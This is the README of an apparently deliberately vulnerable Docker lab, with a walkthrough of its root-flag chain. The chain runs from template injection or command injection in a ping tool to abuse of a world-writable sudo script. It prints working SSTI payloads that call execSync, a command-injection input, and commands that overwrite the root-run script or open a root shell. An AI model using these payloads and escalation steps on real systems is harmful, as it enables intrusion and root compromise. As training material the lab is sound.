# NULL//VOID in Docker — with a privilege-escalation stage

Running the lab in a container gives you a full attack chain that a plain website cannot:

```
web vulnerability  ->  code execution as a low-priv user  ->  escalate to root  ->  root flag
```

Your Windows machine stays out of reach — the container is the blast radius. This matters,
because in hard mode the app has **real remote code execution** (command injection in the ping
tool, and SSTI in the template preview). Never run those against your host unprotected, and
never expose this container to a network.

## Build and run

```powershell
docker compose up --build
```

Then open http://127.0.0.1:8080 (it starts in hard mode). Stop with `Ctrl+C`, or
`docker compose down`.

The host side is pinned to `127.0.0.1`, so the vulnerable app is not reachable from your LAN.
Leave it that way.

## The intended privilege-escalation chain (flag #25)

1. **Get a shell as `nvapp` (the web user).** Use any RCE in the app, for example:
   - **SSTI** at `/preview`:
     `<%= global.process.mainModule.require('child_process').execSync('id').toString() %>`
   - or **command injection** at the ping tool `/tools`: host = `127.0.0.1; id`
   Either one runs commands inside the container as `nvapp`.

2. **Look around.** `sudo -l` shows that `nvapp` may run `/usr/local/bin/cleanup.sh` as root
   with no password:
   ```
   (root) NOPASSWD: /usr/local/bin/cleanup.sh
   ```

3. **Spot the misconfiguration.** That script is **world-writable** (`ls -l /usr/local/bin/cleanup.sh`
   shows `-rwxrwxrwx`). You can rewrite what root is about to run.

4. **Escalate.** Overwrite the script, then run it as root:
   ```sh
   echo 'cat /root/root_flag.txt' > /usr/local/bin/cleanup.sh
   sudo /usr/local/bin/cleanup.sh
   ```
   (Or drop a root shell: `echo 'bash -i' > /usr/local/bin/cleanup.sh; sudo /usr/local/bin/cleanup.sh`.)

5. **Read the root flag** at `/root/root_flag.txt` and submit it on the scoreboard.

## How to do step 1 through the browser alone (no shell tooling)

The SSTI preview will run `execSync` for you and print the output on the page, so you can walk
the whole chain from the `/preview` box:

```
<%= global.process.mainModule.require('child_process').execSync('sudo -l').toString() %>
<%= global.process.mainModule.require('child_process').execSync('ls -l /usr/local/bin/cleanup.sh').toString() %>
<%= global.process.mainModule.require('child_process').execSync("echo 'cat /root/root_flag.txt' > /usr/local/bin/cleanup.sh && sudo /usr/local/bin/cleanup.sh").toString() %>
```

## Reset

Each `docker compose up --build` starts from a fresh database (the `data/` folder is not copied
into the image). To wipe everything including the image layer: `docker compose down --rmi local`.

## Note on Node + SQLite

`db.js` uses the built-in `node:sqlite`. The image is `node:24-slim`, where it is unflagged
(matching the host). If you rebase onto Node 22, start it with `node --experimental-sqlite server.js`.
